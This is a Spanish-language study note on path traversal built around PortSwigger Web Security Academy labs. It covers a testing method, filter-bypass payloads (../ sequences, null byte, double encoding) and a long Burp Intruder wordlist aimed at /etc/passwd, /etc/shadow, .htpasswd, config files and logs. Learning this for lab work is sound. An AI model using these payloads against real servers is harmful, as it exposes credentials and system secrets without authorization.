---
tags:
  - "#apt"
  - "#HackingWeb"
  - "#vulnerabilidades"
aliases:
  - vulns-web
---
# Definición
- Esta vuln entra dentro de la categoría Broken Access Control pues que permite acceder o modificar información mas allá de los limites 
- Path traversal te permite acceder a ciertas rutas, archivos o ubicaciones dentro del servidor web, que no se debería poder acceder, rompiendo el path para cargar archivos de otras ubicaciones fuera de las rutas definidas por el servidor web o incluso cargar archivos en dicho servidor, pero no poder verlos a traves de la propia URL
# Impacto
- Path traversal te permite acceder a ciertas rutas, archivos o ubicaciones dentro del servidor web, que no se debería poder acceder 
# Remediación

# Herramientas
- Repeter
- Intruder
- Diccionarios
# PoC
![[Pasted image 20260616114650.png]]

# Metodología
Siempre mantener lo mas simple posible todo lo que se encuentre potencialmente explotable 

Cuando se instala un servidor web la principal idea es que se define un path específico dentro del sistema de archivos, que contenga archivos del sitio web y que cuando los usuarios accedan al sitio se les sirvan archivos del directorio que contiene la web
Por defecto servidores Linux tiene la ruta `/var/www/` llamado `web root`

Probar cualquier archivo que se cargue en el sistema, revisar como se cargan las imágenes del sitio web, poner en burp que se muestre ese tipo de archivos y prestar atención a rutas con signos de igual `(=)` como a continuación `https://0aaf00a00454215a8301145a002600a6.web-security-academy.net/image?filename=25.jpg` 

Ver si podemos cargar otras imágenes cambiando el nombre y la extensión del archivo puede darnos indicador de que puede ser vulnerable a path traversal, igual buscar archivos similares en cuestión de extensión o características y ver si el parámetro los encuentra si se los pasamos directamente podría darnos indicios de path traversal

En el caso de una imagen, o archivos con extensión podemos tratar de pasar una ruta completa como `etc/passwd` en lugar del archivo `25.jpg`

`https://0aaf00a00454215a8301145a002600a6.web-security-academy.net/image?filename=/etc/passwd`

Revisar si sale esto en la respuesta
`root:x:0:0:root:/root:/bin/bash` o similar

Dado que sabemos que existen rutas siempre en el servidor si vemos que no funciona pasarle la ruta tal cual podemos intentar lo siguiente, podemos pensar que solo se nos permite cargar cosas dentro de la misma ruta, como ejemplo solo cargar de `imagenes` , puede que sea vulnerable pero tenga alguna restricción o filtro 

- En vez de probar rutas absolutas (`/etc/passwd`) podemos ir `atras` con `../etc/passwd` e ir yendo atrás tanto se nos sea posible, pero llegaremos en Linux  un punto tan atrás que no se nos permita seguir yendo en reversa, por lo que se suele poner muchos `../../../` para irse lo mas atrás posibles, y tratar de acceder a `etc/passwd` 
- Si nada de lo anterior funciona podemos intentar el uso de `NULL BYTE` `%00` funciona agregando eso antes de la extensión o tipos de archivos que puede mostrar el servidor `../../../../etc/passwd%00.jpg` usando un poc de una web vulnerable seria así `https://0a7f00330319bcd580ee629700670000.web-security-academy.net/image?filename=../../../../etc/passwd%00.jpg`
- Intentar también el uso de todo doble `....//....//....//....//etc/passwd` para intentar eludir ese primer filtrado `https://0ad500b203a75d7d84f6f4f7006a005d.web-security-academy.net/image?filename=....//....//....//....//....//etc/passwd`
- Si vemos que la app usa rutas completas como `https://0a6000a203b35dea8512032200f7000b.web-security-academy.net/image?filename=/var/www/images/45.jpg` podemos intentar ir n directorios dependiendo de donde estamos en ese momento y pasarle otro archivo algo como lo siguiente `https://0a6000a203b35dea8512032200f7000b.web-security-academy.net/image?filename=/var/www/images/../../../etc/passwd`
- URL Encode los especial characters como `/` usando el propio burp usando `url enconde ALL CHARACTERS` seleccionando solo las barras diagonales  ``https://0a2000c6037d30ed81cdcf6c0068000c.web-security-academy.net/image?filename=..%2f..%2f..%2f..%2fetc%2fpasswd``
- Si no funciona una vez encodear los caracteres especiales porque el firewall los decodifica tenemos que encodearlo como `key characters` o tambien probar con `all characters` de nuevo lo anterior, siendo que lo estamos encodeando doble vez obteniendo lo siguiente:
	- Con key characters `https://0a2000c6037d30ed81cdcf6c0068000c.web-security-academy.net/image?filename=..%252f..%252f..%252f..%252fetc%252fpasswd`
	- Con all characters ``
`https://0a2000c6037d30ed81cdcf6c0068000c.web-security-academy.net/image?filename=..%25%32%66..%25%32%66..%25%32%66..%25%32%66etc%25%32%66passwd`
- Combinar todo lo anterior en un solo ataque para ver si al tener muchos filtros todos se logran pasar y explotar la vulnerabilidad 

# Comandos

# Payloads
Dependiendo del sistema operativo que tiene el servidor habrá archivos por defecto en ciertas rutas ya dadas por el sistema, por ejemplo Linux siempre existirá esta ruta
`/etc/passwd` siendo que otras rutas pueden cambiar de nombre, ubicación etc., pero otros por lo general siempre se mantendrán en la misma ruta, tomar en cuenta que la ruta `/etc/passwd` solo es para Linux ajustar a archivos Windows

- Probar rutas absolutas (`/etc/passwd`)
- Probar ir atrás (`../../../../etc/passwd`)
- Usar `NULL BYTE` (`../../../../etc/passwd%00.jpg`) ajustar la extensión esperada
- Usar doble punto y barra (`....//....//....//....//etc/passwd`)
- Si vemos que la app usa rutas completas como `https://0a6000a203b35dea8512032200f7000b.web-security-academy.net/image?filename=/var/www/images/45.jpg` podemos intentar ir n directorios dependiendo de donde estamos en ese momento y pasarle otro archivo algo como lo siguiente `https://0a6000a203b35dea8512032200f7000b.web-security-academy.net/image?filename=/var/www/images/../../../etc/passwd`
- URL Encode los especial characters como `/` usando el propio burp usando `url enconde ALL CHARACTERS` seleccionando solo las barras diagonales  ``https://0a2000c6037d30ed81cdcf6c0068000c.web-security-academy.net/image?filename=..%2f..%2f..%2f..%2fetc%2fpasswd``
- Si no funciona una vez encodear los caracteres especiales porque el firewall los decodifica tenemos que encodearlo como `key characters` o tambien probar con `all characters` de nuevo lo anterior, siendo que lo estamos encodeando doble vez obteniendo lo siguiente:
	- Con key characters `https://0a2000c6037d30ed81cdcf6c0068000c.web-security-academy.net/image?filename=..%252f..%252f..%252f..%252fetc%252fpasswd`
	- Con all characters ``
`https://0a2000c6037d30ed81cdcf6c0068000c.web-security-academy.net/image?filename=..%25%32%66..%25%32%66..%25%32%66..%25%32%66etc%25%32%66passwd`



Cheat sheet pasar a intruder ajustando la posición pudiendo ser .jpg o sin extensión probar de ambas maneras, saber que clase de S.O es para usar los archivos existentes dado el sistema operativo
```
/etc/master.passwd
/master.passwd
etc/passwd
etc/shadow%00
/etc/passwd
/etc/passwd%00
../etc/passwd
../etc/passwd%00
../../etc/passwd
../../etc/passwd%00
../../../etc/passwd
../../../etc/passwd%00
../../../../etc/passwd
../../../../etc/passwd%00
../../../../../etc/passwd
../../../../../etc/passwd%00
../../../../../../etc/passwd
../../../../../../etc/passwd%00
../../../../../../../etc/passwd
../../../../../../../etc/passwd%00
../../../../../../../../etc/passwd
../../../../../../../../etc/passwd%00
../../../../../../../../../etc/passwd
../../../../../../../../../etc/passwd%00
../../../../../../../../../../etc/passwd
../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../etc/passwd
../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../../../../../../etc/passwd%00
../../../../../../../../../../../../../../../../../../../../../../etc/shadow%00
../../../../../../etc/passwd&=%3C%3C%3C%3C
../../../administrator/inbox
../../../../../../../dev
....//....//....//etc/passwd
....//....//....//....//....//....//....//....//....//etc/passwd
..%252f..%252f..%252fetc%252fpasswd
..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd
.htpasswd
passwd
passwd.dat
pass.dat
.htpasswd
/.htpasswd
../.htpasswd
.passwd
/.passwd
../.passwd
.pass
../.pass
members/.htpasswd
member/.htpasswd
user/.htpasswd
users/.htpasswd
root/.htpasswd
db.php
data.php
database.asp
database.js
database.php
dbase.php a
admin/access_log
../users.db.php
users.db.php
/core/config.php
config.php
config.js
../config.js
config.asp
../config.asp
_config.php
../_config.php
../_config.php%00
../config.php
config.inc.php
../config.inc.php
/config.asp
../config.asp
/../../../../pswd
/admin/install.php
../install.php
install.php
..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd
..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fshadow
..%2F..%2F..%2F%2F..%2F..%2Fetc/passwd
..%2F..%2F..%2F%2F..%2F..%2Fetc/shadow
..%2F..%2F..%2F%2F..%2F..%2F%2Fvar%2Fnamed
..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c/boot.ini
/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd
/..\..\..\..\..\..\winnt\win.ini
../../windows/win.ini
..//..//..//..//..//boot.ini
..\../..\../boot.ini
..\../..\../..\../..\../boot.ini
\…..\\\…..\\\…..\\\
=3D “/..” . “%2f..
d:\AppServ\MySQL
c:\AppServ\MySQL
c:WINDOWS/system32/
/C:\Program Files\
/D:\Program Files\
/C:/inetpub/ftproot/
/boot/grub/grub.conf
/proc/interrupts
/proc/cpuinfo
/proc/meminfo
../apache/logs/error.log
../apache/logs/access.log
../../apache/logs/error.log
../../apache/logs/access.log
../../../apache/logs/error.log
../../../apache/logs/access.log
../../../../../../../etc/httpd/logs/acces_log
../../../../../../../etc/httpd/logs/acces.log
../../../../../../../etc/httpd/logs/error_log
../../../../../../../etc/httpd/logs/error.log
../../../../../../../var/www/logs/access_log
../../../../../../../var/www/logs/access.log
../../../../../../../usr/local/apache/logs/access_ log
../../../../../../../usr/local/apache/logs/access. log
../../../../../../../var/log/apache/access_log
../../../../../../../var/log/apache2/access_log
../../../../../../../var/log/apache/access.log
../../../../../../../var/log/apache2/access.log
../../../../../../../var/log/access_log
../../../../../../../var/log/access.log
../../../../../../../var/www/logs/error_log
../../../../../../../var/www/logs/error.log
../../../../../../../usr/local/apache/logs/error_l og
../../../../../../../usr/local/apache/logs/error.l og
../../../../../../../var/log/apache/error_log
../../../../../../../var/log/apache2/error_log
../../../../../../../var/log/apache/error.log
../../../../../../../var/log/apache2/error.log
../../../../../../../var/log/error_log
../../../../../../../var/log/error.log
/etc/init.d/apache
/etc/init.d/apache2
/etc/httpd/httpd.conf
/etc/apache/apache.conf
/etc/apache/httpd.conf
/etc/apache2/apache2.conf
/etc/apache2/httpd.conf
/usr/local/apache2/conf/httpd.conf
/usr/local/apache/conf/httpd.conf
/opt/apache/conf/httpd.conf
/home/apache/httpd.conf
/home/apache/conf/httpd.conf
/etc/apache2/sites-available/default
/etc/apache2/vhosts.d/default_vhost.include
/etc/passwd
/etc/shadow
/etc/group
/etc/security/group
/etc/security/passwd
/etc/security/user
/etc/security/environ
/etc/security/limits
/usr/lib/security/mkuser.default
```
# Ejercicios
[[1.- File path traversal, traversal sequences blocked with absolute path bypass]]
[[2.- File path traversal, simple case]]
[[3.- File path traversal, validation of file extension with null byte bypass]]
[[4.- File path traversal, traversal sequences stripped non-recursively]]
[[5.- File path traversal, validation of start of path]]
[[6.- File path traversal, traversal sequences stripped with superfluous URL-decode]]

# Referencias

https://portswigger.net/web-security/file-path-traversal#what-is-path-traversal
